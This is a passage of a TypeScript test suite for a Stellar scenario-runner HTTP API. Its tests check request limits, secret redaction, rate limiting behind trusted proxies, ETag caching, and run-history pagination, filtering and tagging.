  it("rejects oversized request bodies before validation or execution", async () => {
    const response = await createApp({ config: { ...config, bodyLimitBytes: 1_024 } }).inject({
      method: "POST",
      url: "/api/v1/runs",
      headers: { "content-type": "application/json" },
      payload: JSON.stringify({ scenarioId: "xlm-payment", padding: "x".repeat(2_000) }),
    });
    expect(response.statusCode).toBe(413);
    expect(response.json().error.code).toBe("INVALID_REQUEST");
  });

  it("enforces the scenario definition limit even when the API body limit is configured higher", async () => {
    const definition = completeScenario() as ReturnType<typeof completeScenario> & { padding?: string };
    definition.padding = "x".repeat(20_000);
    const response = await createApp({ config: { ...config, bodyLimitBytes: 32_768 } }).inject({
      method: "POST", url: "/api/v1/runs/definitions", payload: definition,
    });
    expect(response.statusCode).toBe(400);
    expect(response.json().error.code).toBe("INVALID_SCENARIO");
  });

  it("starts and completes a run without exposing secrets", async () => {
    const app = createApp();
    const started = await app.inject({
      method: "POST",
      url: "/api/v1/runs",
      payload: { scenarioId: "xlm-payment", inputs: {} },
    });
    expect(started.statusCode).toBe(202);
    const id = started.json().id as string;

    await vi.waitFor(async () => {
      const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      expect(response.json().status).toBe("passed");
      expect(response.json().summary.totalDurationMs).toBeGreaterThanOrEqual(0);
      for (const step of response.json().steps) {
        expect(step.startedAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
        expect(step.durationMs).toBeGreaterThanOrEqual(0);
      }
      expect(response.body).not.toMatch(/S[A-Z2-7]{55}/);
    });
  });

  it("preserves completed steps when a later step fails", async () => {
    const failingLedger: LedgerGateway = {
      execute: vi.fn(async (_scenario, options) => {
        options?.onStep?.({ id: "fund-accounts", type: "fundAccounts", status: "passed", message: "Funded." });
        options?.onStep?.({
          id: "send-xlm",
          type: "payment",
          status: "failed",
          stellarTransactionCode: "tx_failed",
          stellarOperationCodes: ["op_underfunded"],
          message: "Stellar rejected the payment.",
        });
        throw new SafeRunError({
          code: "STELLAR_INSUFFICIENT_BALANCE",
          message: "Stellar rejected the payment.",
          category: "stellar",
          retryable: false,
          failedStepId: "send-xlm",
          stellarTransactionCode: "tx_failed",
          stellarOperationCodes: ["op_underfunded"],
        });
      }),
    };
    const app = createApp({ ledger: failingLedger });
    const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
    const id = started.json().id as string;

    await vi.waitFor(async () => {
      const report = (await app.inject({ method: "GET", url: `/api/v1/runs/${id}` })).json();
      expect(report.status).toBe("failed");
      expect(report.steps).toHaveLength(2);
      expect(report.summary).toMatchObject({ stepsPassed: 1, stepsFailed: 1 });
      expect(report.error).toMatchObject({
        code: "STELLAR_INSUFFICIENT_BALANCE",
        failedStepId: "send-xlm",
        stellarOperationCodes: ["op_underfunded"],
      });
    });
  });

  it("enforces the overall run timeout with a sanitized structured error", async () => {
    const stalledLedger: LedgerGateway = { execute: vi.fn(() => new Promise<LedgerExecution>(() => undefined)) };
    const app = createApp({ config: { ...config, runTimeoutMs: 25 }, ledger: stalledLedger });
    const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
    const id = started.json().id as string;

    await vi.waitFor(async () => {
      const report = (await app.inject({ method: "GET", url: `/api/v1/runs/${id}` })).json();
      expect(report.status).toBe("failed");
      expect(report.error).toMatchObject({ code: "RUN_TIMEOUT", category: "timeout", retryable: true });
    }, { timeout: 1_000 });
  });

  it("rejects run creation when the concurrency limit is reached", async () => {
    let release!: (value: LedgerExecution) => void;
    const blockedLedger: LedgerGateway = {
      execute: vi.fn(() => new Promise<LedgerExecution>((resolve) => { release = resolve; })),
    };
    const app = createApp({ config: { ...config, maxConcurrentRuns: 1 }, ledger: blockedLedger });
    const first = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
    expect(first.statusCode).toBe(202);
    await vi.waitFor(() => expect(blockedLedger.execute).toHaveBeenCalled());
    const second = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
    expect(second.statusCode).toBe(503);
    expect(second.json().error.code).toBe("RUNNER_AT_CAPACITY");
    release({ steps: [], assertions: [] });
  });

  it("applies a stricter per-client rate limit to run creation", async () => {
    const app = createApp({ config: { ...config, runRateLimitMax: 1 } });
    expect((await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } })).statusCode).toBe(202);
    const limited = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
    expect(limited.statusCode).toBe(429);
    expect(limited.json().error.code).toBe("RATE_LIMITED");
    expect(limited.headers["x-ratelimit-limit"]).toBe("1");
    expect(limited.headers["retry-after"]).toBeTruthy();
  });

  describe("trusted proxy handling", () => {
    const limitedConfig: AppConfig = { ...config, rateLimitMax: 1 };
    const request = (app: AppInstance, remoteAddress: string, forwardedFor: string) => app.inject({
      method: "GET", url: "/openapi.json", remoteAddress, headers: { "x-forwarded-for": forwardedFor },
    });

    it("ignores forwarding headers by default", async () => {
      const app = createApp({ config: limitedConfig });
      expect((await request(app, "10.0.0.1", "198.51.100.1")).statusCode).toBe(200);
      // A new spoofed address must not yield a fresh quota.
      expect((await request(app, "10.0.0.1", "198.51.100.2")).statusCode).toBe(429);
      // A different peer keeps its own quota whatever it claims.
      expect((await request(app, "10.0.0.2", "198.51.100.1")).statusCode).toBe(200);
    });

    it("limits by forwarded client address behind a trusted proxy", async () => {
      const app = createApp({ config: { ...limitedConfig, trustedProxies: ["10.0.0.0/8"] } });
      expect((await request(app, "10.0.0.1", "198.51.100.1")).statusCode).toBe(200);
      expect((await request(app, "10.0.0.1", "198.51.100.2")).statusCode).toBe(200);
      // The same client through another trusted proxy shares one quota.
      expect((await request(app, "10.0.0.2", "198.51.100.1")).statusCode).toBe(429);
    });

    it("ignores forwarding headers from peers that are not trusted proxies", async () => {
      const app = createApp({ config: { ...limitedConfig, trustedProxies: ["10.0.0.0/8"] } });
      expect((await request(app, "203.0.113.9", "198.51.100.1")).statusCode).toBe(200);
      expect((await request(app, "203.0.113.9", "198.51.100.2")).statusCode).toBe(429);
    });

    it("ignores addresses a client prepends before the trusted proxy's entry", async () => {
      const app = createApp({ config: { ...limitedConfig, trustedProxies: ["10.0.0.0/8"] } });
      expect((await request(app, "10.0.0.1", "192.0.2.1, 198.51.100.1")).statusCode).toBe(200);
      expect((await request(app, "10.0.0.1", "192.0.2.2, 198.51.100.1")).statusCode).toBe(429);
    });
  });

  // ── Issue #76: run retention metadata ────────────────────────────────────
  describe("run retention metadata", () => {
    it("does not claim a terminal expiresAt while a run is still active", async () => {
      let release!: (value: LedgerExecution) => void;
      const blockedLedger: LedgerGateway = { execute: vi.fn(() => new Promise<LedgerExecution>((resolve) => { release = resolve; })) };
      const app = createApp({ ledger: blockedLedger });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      const active = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      expect(active.json().status).not.toMatch(/passed|failed/);
      expect(active.json()).not.toHaveProperty("expiresAt");
      await vi.waitFor(() => expect(blockedLedger.execute).toHaveBeenCalled());
      release({ steps: [], assertions: [] });
    });

    it("reports a correct expiresAt hint for a terminal run, derived from the configured retention", async () => {
      const retentionMs = 60_000;
      const app = createApp({ config: { ...config, runRetentionMs: retentionMs } });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      let run: { status: string; expiresAt?: string; completedAt?: string } | undefined;
      await vi.waitFor(async () => {
        run = (await app.inject({ method: "GET", url: `/api/v1/runs/${id}` })).json();
        expect(run!.status).toBe("passed");
      });
      expect(run!.expiresAt).toBe(new Date(Date.parse(run!.completedAt!) + retentionMs).toISOString());

      const report = await app.inject({ method: "GET", url: `/api/v1/runs/${id}/report` });
      expect(report.statusCode).toBe(200);
      expect(report.json().expiresAt).toBe(run!.expiresAt);
    });

    it("returns RUN_NOT_FOUND for a run that has expired out of the store", async () => {
      let now = Date.parse("2026-08-09T00:00:00.000Z");
      const app = createApp({ config: { ...config, runRetentionMs: 1_000 }, clock: () => now });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(async () => expect((await app.inject({ method: "GET", url: `/api/v1/runs/${id}` })).json().status).toBe("passed"));
      now += 1_001;
      const expired = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      expect(expired.statusCode).toBe(404);
      expect(expired.json().error.code).toBe("RUN_NOT_FOUND");
    });

    it("returns RUN_NOT_FOUND for a run evicted early under capacity pressure, same as a truly-gone run", async () => {
      const app = createApp({ config: { ...config, maxStoredRuns: 1 } });
      const first = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const firstId = first.json().id as string;
      await vi.waitFor(async () => expect((await app.inject({ method: "GET", url: `/api/v1/runs/${firstId}` })).json().status).toBe("passed"));
      const firstRead = await app.inject({ method: "GET", url: `/api/v1/runs/${firstId}` });
      // Starting a second run evicts the first terminal run once the store is at capacity.
      await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const evicted = await app.inject({
        method: "GET",
        url: `/api/v1/runs/${firstId}`,
        headers: { "if-none-match": firstRead.headers.etag as string },
      });
      expect(evicted.statusCode).toBe(404);
      expect(evicted.json().error.code).toBe("RUN_NOT_FOUND");
    });
  });

  describe("conditional run report reads (#163)", () => {
    it("returns a revalidation ETag and an empty 304 for an unchanged existing report", async () => {
      const app = createApp();
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(async () => {
        const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(response.json().status).toBe("passed");
      });

      const first = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      const etag = first.headers.etag as string;
      expect(etag).toMatch(/^"[a-f0-9]{64}"$/);
      expect(first.headers["cache-control"]).toBe("no-cache");
      expect(first.statusCode).toBe(200);

      const unchanged = await app.inject({
        method: "GET",
        url: `/api/v1/runs/${id}`,
        headers: { "if-none-match": `"stale", W/${etag}` },
      });
      expect(unchanged.statusCode).toBe(304);
      expect(unchanged.body).toBe("");

      const downloaded = await app.inject({ method: "GET", url: `/api/v1/runs/${id}/report` });
      const downloadEtag = downloaded.headers.etag as string;
      expect(downloaded.statusCode).toBe(200);
      const unchangedDownload = await app.inject({
        method: "GET",
        url: `/api/v1/runs/${id}/report`,
        headers: { "if-none-match": downloadEtag },
      });
      expect(unchangedDownload.statusCode).toBe(304);
      expect(unchangedDownload.body).toBe("");
    });

    it("changes the ETag when evidence or terminal status changes", async () => {
      let resolveExecution!: (execution: LedgerExecution) => void;
      let executionOptions: LedgerExecutionOptions | undefined;
      const activeLedger: LedgerGateway = {
        execute: vi.fn((_scenario, options) => {
          executionOptions = options;
          return new Promise<LedgerExecution>((resolve) => { resolveExecution = resolve; });
        }),
      };
      const app = createApp({ ledger: activeLedger });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(() => expect(activeLedger.execute).toHaveBeenCalled());

      const initial = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      const initialTag = initial.headers.etag as string;
      expect(initial.json().steps).toEqual([]);

      const step = { id: "send-xlm", type: "payment", status: "passed" as const, message: "Confirmed." };
      executionOptions?.onStep?.(step);
      let evidenceRead = initial;
      await vi.waitFor(async () => {
        evidenceRead = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(evidenceRead.json().steps).toEqual([step]);
      });
      const evidenceTag = evidenceRead.headers.etag as string;
      expect(evidenceTag).not.toBe(initialTag);
      expect((await app.inject({
        method: "GET",
        url: `/api/v1/runs/${id}`,
        headers: { "if-none-match": initialTag },
      })).statusCode).toBe(200);

      resolveExecution({ steps: [step], assertions: [] });
      let terminalRead = evidenceRead;
      await vi.waitFor(async () => {
        terminalRead = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(terminalRead.json().status).toBe("passed");
      });
      expect(terminalRead.headers.etag).not.toBe(evidenceTag);
      const terminalTag = terminalRead.headers.etag as string;
      const unchangedTerminal = await app.inject({
        method: "GET",
        url: `/api/v1/runs/${id}`,
        headers: { "if-none-match": terminalTag },
      });
      expect(unchangedTerminal.statusCode).toBe(304);
    });
  });

  // ── Issue #77: unsupported content type ──────────────────────────────────
  describe("content type handling", () => {
    it.each([
      ["/api/v1/scenarios/validate"],
      ["/api/v1/runs/definitions"],
    ])("returns 415 UNSUPPORTED_MEDIA_TYPE for text/plain on %s", async (url) => {
      const response = await createApp().inject({ method: "POST", url, headers: { "content-type": "text/plain" }, payload: "not a scenario" });
      expect(response.statusCode).toBe(415);
      expect(response.json().error).toMatchObject({ code: "UNSUPPORTED_MEDIA_TYPE" });
      expect(response.json().error.requestId).toBeTruthy();
    });

    it("returns 415 UNSUPPORTED_MEDIA_TYPE for an unsupported binary content type", async () => {
      const response = await createApp().inject({
        method: "POST",
        url: "/api/v1/runs/definitions",
        headers: { "content-type": "application/octet-stream" },
        payload: Buffer.from([0x00, 0x01, 0x02]),
      });
      expect(response.statusCode).toBe(415);
      expect(response.json().error.code).toBe("UNSUPPORTED_MEDIA_TYPE");
    });

    it("still accepts YAML with a charset parameter", async () => {
      const yaml = `schemaVersion: 1\nid: api-yaml-charset\nversion: 1\nname: API YAML\ndescription: Submitted as YAML with charset.\nnetwork: testnet\naccounts:\n  - { id: sender, generate: true, fund: true }\n  - { id: recipient, generate: true, fund: true }\nassets:\n  - { id: xlm, type: native }\nsteps:\n  - { id: pay, type: payment, from: sender, to: recipient, asset: xlm, amount: \"1\" }\nassertions:\n  - { type: stepSucceeded, step: pay }\n`;
      const response = await createApp().inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        headers: { "content-type": "application/yaml; charset=utf-8" },
        payload: yaml,
      });
      expect(response.statusCode).toBe(200);
    });

    it("still accepts normal JSON", async () => {
      const response = await createApp().inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        headers: { "content-type": "application/json" },
        payload: completeScenario(),
      });
      expect(response.statusCode).toBe(200);
    });
  });

  // ── Issue #78: strict query/path schemas on version endpoints ───────────
  describe("version endpoint request-shape validation", () => {
    function publishedApp() {
      return createApp({ config: { ...config, persistenceMode: "disabled" } });
    }

    it.each([
      ["/api/v1/scenarios/xlm-payment/versions?limit="],
      ["/api/v1/scenarios/xlm-payment/versions?limit=1.5"],
      ["/api/v1/scenarios/xlm-payment/versions?limit=1e2"],
      ["/api/v1/scenarios/xlm-payment/versions?limit=1&limit=2"],
      ["/api/v1/scenarios/xlm-payment/versions?limit=0"],
      ["/api/v1/scenarios/xlm-payment/versions?limit=101"],
      ["/api/v1/scenarios/xlm-payment/versions?cursor=1.5"],
      ["/api/v1/scenarios/xlm-payment/versions?unknown=1"],
      ["/api/v1/scenarios/xlm-payment/versions/1.5"],
      ["/api/v1/scenarios/xlm-payment/versions/1e2"],
      ["/api/v1/scenarios/xlm-payment/versions/"],
      ["/api/v1/scenarios/xlm-payment/versions/1/export?format=xml"],
      ["/api/v1/scenarios/xlm-payment/versions/1/export?unknown=1"],
    ])("rejects malformed request shape for %s with INVALID_REQUEST", async (url) => {
      const response = await publishedApp().inject({ method: "GET", url });
      expect([400, 404]).toContain(response.statusCode);
      if (response.statusCode === 400) expect(response.json().error.code).toBe("INVALID_REQUEST");
    });

    it("accepts boundary values for limit (1 and 100) and version (1)", async () => {
      const app = publishedApp();
      // Persistence is disabled in this suite, so these resolve to 503 PERSISTENCE_REQUIRED
      // rather than 404/200 — the point here is that schema validation passes (no 400).
      for (const url of [
        "/api/v1/scenarios/xlm-payment/versions?limit=1",
        "/api/v1/scenarios/xlm-payment/versions?limit=100",
        "/api/v1/scenarios/xlm-payment/versions/1",
        "/api/v1/scenarios/xlm-payment/versions/1/export?format=json",
      ]) {
        const response = await app.inject({ method: "GET", url });
        expect(response.statusCode).toBe(503);
      }
    });
  });

  // ── Issue #41: paginated runs listing ────────────────────────────────────
  describe("runs listing pagination", () => {
    // Allow every started run to be admitted regardless of completion timing.
    const listingConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    async function startRuns(app: AppInstance, count: number): Promise<string[]> {
      const ids: string[] = [];
      for (let index = 0; index < count; index += 1) {
        const response = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment", inputs: {} } });
        expect(response.statusCode).toBe(202);
        ids.push(response.json().id as string);
      }
      return ids;
    }

    it("defaults to a limit of 20 and omits nextOffset when every run fits", async () => {
      const app = createApp({ config: listingConfig });
      const ids = await startRuns(app, 3);
      const response = await app.inject({ method: "GET", url: "/api/v1/runs" });
      expect(response.statusCode).toBe(200);
      const body = response.json();
      expect(body.limit).toBe(20);
      expect(body.offset).toBe(0);
      expect(body.items).toHaveLength(3);
      expect(body.items.map((run: { id: string }) => run.id).sort()).toEqual([...ids].sort());
      expect(body).not.toHaveProperty("nextOffset");
    });

    it("returns nextOffset while more runs exist and pages through every run exactly once", async () => {
      let now = Date.parse("2026-01-01T00:00:00.000Z");
      const app = createApp({ config: listingConfig, clock: () => (now += 1_000) });
      const ids = await startRuns(app, 5);

      const first = (await app.inject({ method: "GET", url: "/api/v1/runs?limit=2" })).json();
      expect(first.items).toHaveLength(2);
      expect(first.nextOffset).toBe(2);

      const second = (await app.inject({ method: "GET", url: `/api/v1/runs?limit=2&offset=${first.nextOffset}` })).json();
      expect(second.items).toHaveLength(2);
      expect(second.nextOffset).toBe(4);

      const third = (await app.inject({ method: "GET", url: `/api/v1/runs?limit=2&offset=${second.nextOffset}` })).json();
      expect(third.items).toHaveLength(1);
      expect(third).not.toHaveProperty("nextOffset");

      const seen = [...first.items, ...second.items, ...third.items].map((run: { id: string }) => run.id);
      expect(new Set(seen).size).toBe(5);
      // Newest first.
      expect(seen).toEqual([...ids].reverse());
    });

    it("accepts the maximum limit of 100", async () => {
      const response = await createApp({ config: listingConfig }).inject({ method: "GET", url: "/api/v1/runs?limit=100" });
      expect(response.statusCode).toBe(200);
      expect(response.json().limit).toBe(100);
    });

    it("returns an empty page for an offset past the end", async () => {
      const app = createApp({ config: listingConfig });
      await startRuns(app, 1);
      const response = await app.inject({ method: "GET", url: "/api/v1/runs?offset=10" });
      expect(response.statusCode).toBe(200);
      expect(response.json().items).toEqual([]);
      expect(response.json()).not.toHaveProperty("nextOffset");
    });

    it.each([
      ["limit=0", "limit"],
      ["limit=101", "limit"],
      ["limit=-1", "limit"],
      ["limit=1.5", "limit"],
      ["limit=abc", "limit"],
      ["offset=-1", "offset"],
      ["offset=1.5", "offset"],
      ["offset=1e2", "offset"],
    ])("rejects out-of-range or malformed %s with a descriptive 400", async (query, parameter) => {
      const response = await createApp({ config: listingConfig }).inject({ method: "GET", url: `/api/v1/runs?${query}` });
      expect(response.statusCode).toBe(400);
      const error = response.json().error;
      expect(error.code).toBe("INVALID_REQUEST");
      expect(error.message).toContain(parameter);
    });

    it("rejects unknown query parameters with 400", async () => {
      const response = await createApp({ config: listingConfig }).inject({ method: "GET", url: "/api/v1/runs?page=2" });
      expect(response.statusCode).toBe(400);
      expect(response.json().error.code).toBe("INVALID_REQUEST");
    });
  });

  // ── Issue #230: filter run history by terminal status ────────────────────
  describe("run history status filtering", () => {
    const filterConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    function statusLedger(): LedgerGateway {
      return {
        execute: vi.fn(async (scenario: Scenario): Promise<LedgerExecution> => {
          if (scenario.id === "failing-scenario") {
            throw new SafeRunError({
              code: "STELLAR_INSUFFICIENT_BALANCE",
              message: "Stellar rejected the payment.",
              category: "stellar",
              retryable: false,
            });
          }
          return { steps: [], assertions: [] };
        }),
      };
    }

    async function waitForTerminal(app: AppInstance, id: string, status: string) {
      await vi.waitFor(async () => {
        const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(response.json().status).toBe(status);
      });
    }

    it("returns only runs matching the requested terminal status", async () => {
      const app = createApp({ config: filterConfig, ledger: statusLedger() });
      const passed = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const failed = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "failing-scenario" } });
      await waitForTerminal(app, passed.json().id, "passed");
      await waitForTerminal(app, failed.json().id, "failed");

      const passedPage = await app.inject({ method: "GET", url: "/api/v1/runs?status=passed" });
      expect(passedPage.statusCode).toBe(200);
      expect(passedPage.json().items.map((run: { id: string }) => run.id)).toEqual([passed.json().id]);
      expect(passedPage.json().hasMore).toBe(false);

      const failedPage = await app.inject({ method: "GET", url: "/api/v1/runs?status=failed" });
      expect(failedPage.statusCode).toBe(200);
      expect(failedPage.json().items.map((run: { id: string }) => run.id)).toEqual([failed.json().id]);

      const cancelledPage = await app.inject({ method: "GET", url: "/api/v1/runs?status=cancelled" });
      expect(cancelledPage.statusCode).toBe(200);
      expect(cancelledPage.json().items).toEqual([]);
      expect(cancelledPage.json().hasMore).toBe(false);
    });

    it("applies the status filter before pagination with stable hasMore", async () => {
      let now = Date.parse("2026-02-01T00:00:00.000Z");
      const app = createApp({ config: filterConfig, ledger: statusLedger(), clock: () => (now += 1_000) });
      const passedIds: string[] = [];
      for (let index = 0; index < 3; index += 1) {
        const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
        passedIds.push(started.json().id as string);
        await waitForTerminal(app, started.json().id, "passed");
        const failed = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "failing-scenario" } });
        await waitForTerminal(app, failed.json().id, "failed");
      }

      const first = (await app.inject({ method: "GET", url: "/api/v1/runs?status=passed&limit=2" })).json();
      expect(first.items).toHaveLength(2);
      expect(first.hasMore).toBe(true);

      const second = (await app.inject({ method: "GET", url: `/api/v1/runs?status=passed&limit=2&offset=${first.nextOffset}` })).json();
      expect(second.items).toHaveLength(1);
      expect(second.hasMore).toBe(false);

      const seen = [...first.items, ...second.items].map((run: { id: string }) => run.id);
      expect(seen).toEqual([...passedIds].reverse());
    });

    it.each(["running", "pending", "PASSED", "unknown", ""])("rejects unsupported status %j with the standard validation envelope", async (status) => {
      const response = await createApp({ config: filterConfig }).inject({
        method: "GET",
        url: `/api/v1/runs?status=${encodeURIComponent(status)}`,
      });
      expect(response.statusCode).toBe(400);
      expect(response.json().error).toMatchObject({ code: "INVALID_REQUEST" });
      expect(response.json().error.message).toContain("status");
    });
  });

  // ── Issue #231: filter run history by scenario ID ────────────────────────
  describe("run history scenarioId filtering", () => {
    const filterConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    async function waitForTerminal(app: AppInstance, id: string) {
      await vi.waitFor(async () => {
        const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(response.json().status).toBe("passed");
      });
    }

    it("returns matching runs, an empty page for non-matching, and everything when unfiltered", async () => {
      const app = createApp({ config: filterConfig });
      const payment = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const trustline = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "trustline-setup" } });
      await waitForTerminal(app, payment.json().id);
      await waitForTerminal(app, trustline.json().id);

      const matching = await app.inject({ method: "GET", url: "/api/v1/runs?scenarioId=xlm-payment" });
      expect(matching.statusCode).toBe(200);
      expect(matching.json().items.map((run: { id: string }) => run.id)).toEqual([payment.json().id]);

      const nonMatching = await app.inject({ method: "GET", url: "/api/v1/runs?scenarioId=does-not-exist" });
      expect(nonMatching.statusCode).toBe(200);
      expect(nonMatching.json().items).toEqual([]);
      expect(nonMatching.json().hasMore).toBe(false);

      const unfiltered = await app.inject({ method: "GET", url: "/api/v1/runs" });
      expect(unfiltered.json().items).toHaveLength(2);
    });

    it("rejects an empty scenarioId value", async () => {
      const response = await createApp({ config: filterConfig }).inject({ method: "GET", url: "/api/v1/runs?scenarioId=" });
      expect(response.statusCode).toBe(400);
      expect(response.json().error.code).toBe("INVALID_REQUEST");
    });
  });

  // ── Issue #145: run tagging API ──────────────────────────────────────────
  describe("run tagging", () => {
    const taggingConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    it("stores tags on run creation and exposes them in the run report", async () => {
      const app = createApp({ config: taggingConfig });
      const started = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        payload: { scenarioId: "xlm-payment", inputs: {}, tags: ["staging", "pre-prod"] },
      });
      expect(started.statusCode).toBe(202);
      expect(started.json().tags).toEqual(["staging", "pre-prod"]);
      const id = started.json().id as string;

      await vi.waitFor(async () => {
        const report = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(report.json().status).toBe("passed");
        expect(report.json().tags).toEqual(["staging", "pre-prod"]);
      });

      const download = await app.inject({ method: "GET", url: `/api/v1/runs/${id}/report` });
      expect(download.statusCode).toBe(200);
      expect(download.json().tags).toEqual(["staging", "pre-prod"]);
    });

    it("filters runs by tag via GET /api/v1/runs?tag=<tag>", async () => {
      const app = createApp({ config: taggingConfig });
      const staging = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        payload: { scenarioId: "xlm-payment", tags: ["staging"] },
      });
      const preProd = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        payload: { scenarioId: "xlm-payment", tags: ["pre-prod"] },
      });
      const untagged = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        payload: { scenarioId: "xlm-payment" },
      });
      expect(staging.statusCode).toBe(202);
      expect(preProd.statusCode).toBe(202);
      expect(untagged.statusCode).toBe(202);

      const filtered = await app.inject({ method: "GET", url: "/api/v1/runs?tag=staging" });
      expect(filtered.statusCode).toBe(200);
      expect(filtered.json().items.map((run: { id: string }) => run.id)).toEqual([staging.json().id]);

      const none = await app.inject({ method: "GET", url: "/api/v1/runs?tag=unknown-tag" });
      expect(none.statusCode).toBe(200);
      expect(none.json().items).toEqual([]);
    });

    it.each([
      ["too many tags", { tags: Array.from({ length: 11 }, (_, i) => `tag-${i}`) }],
      ["a tag longer than 32 characters", { tags: ["x".repeat(33)] }],
      ["a tag with invalid characters", { tags: ["bad tag!"] }],
      ["a non-string tag entry", { tags: [123] }],
      ["a non-array tags value", { tags: "staging" }],
    ])("rejects %s with 400", async (_label, extra) => {
      const response = await createApp({ config: taggingConfig }).inject({
        method: "POST",
        url: "/api/v1/runs",
        payload: { scenarioId: "xlm-payment", ...extra },
      });
      expect(response.statusCode).toBe(400);
      expect(response.json().error.code).toBe("INVALID_REQUEST");
    });
  });

  // ── Issue #232: filter run history by creation-time range ────────────────
  describe("run history creation-time range filtering", () => {
    const filterConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    async function waitForTerminal(app: AppInstance, id: string) {
      await vi.waitFor(async () => {
        const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(response.json().status).toBe("passed");
      });
    }

    it("applies inclusive lower and exclusive upper UTC bounds before pagination", async () => {
      let now = Date.parse("2026-03-01T00:00:00.000Z");
      const app = createApp({ config: filterConfig, clock: () => (now += 1_000) });
      const ids: string[] = [];
      for (let index = 0; index < 4; index += 1) {
        const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
        ids.push(started.json().id as string);
        await waitForTerminal(app, started.json().id);
      }

      const from = "2026-03-01T00:00:01.000Z";
      const to = "2026-03-01T00:00:03.000Z";
      const response = await app.inject({
        method: "GET",
        url: `/api/v1/runs?createdFrom=${encodeURIComponent(from)}&createdTo=${encodeURIComponent(to)}`,
      });
      expect(response.statusCode).toBe(200);
      expect(response.json().items.map((run: { id: string }) => run.id)).toEqual([ids[1], ids[0]]);
      expect(response.json().hasMore).toBe(false);
    });

    it.each([
      ["createdFrom=not-a-date"],
      ["createdTo=not-a-date"],
      ["createdFrom=2026-03-01"],
      ["createdFrom=2026-03-01T00:00:00.000Z&createdTo=2026-02-01T00:00:00.000Z"],
    ])("rejects malformed or reversed ranges for %s with the standard error shape", async (query) => {
      const response = await createApp({ config: filterConfig }).inject({ method: "GET", url: `/api/v1/runs?${query}` });
      expect(response.statusCode).toBe(400);
      expect(response.json().error).toMatchObject({ code: "INVALID_REQUEST" });
      expect(response.json().error.requestId).toBeTruthy();
    });
  });

  // ── Issue #233: cursor pagination for run history ────────────────────────
  describe("run history cursor pagination", () => {
    const filterConfig: AppConfig = { ...config, maxConcurrentRuns: 10 };

    async function waitForTerminal(app: AppInstance, id: string) {
      await vi.waitFor(async () => {
        const response = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(response.json().status).toBe("passed");
      });
    }

    it("traverses forward deterministically while new runs are inserted between pages", async () => {
      let now = Date.parse("2026-04-01T00:00:00.000Z");
      const app = createApp({ config: filterConfig, clock: () => (now += 1_000) });
      const original: string[] = [];
      for (let index = 0; index < 4; index += 1) {
        const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
        original.push(started.json().id as string);
        await waitForTerminal(app, started.json().id);
      }

      const first = (await app.inject({ method: "GET", url: "/api/v1/runs?limit=2" })).json();
      expect(first.items).toHaveLength(2);
      expect(first.hasMore).toBe(true);
      expect(typeof first.nextCursor).toBe("string");

      const inserted = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      await waitForTerminal(app, inserted.json().id);

      const second = (await app.inject({
        method: "GET",
        url: `/api/v1/runs?limit=2&cursor=${encodeURIComponent(first.nextCursor)}`,
      })).json();
      expect(second.items).toHaveLength(2);
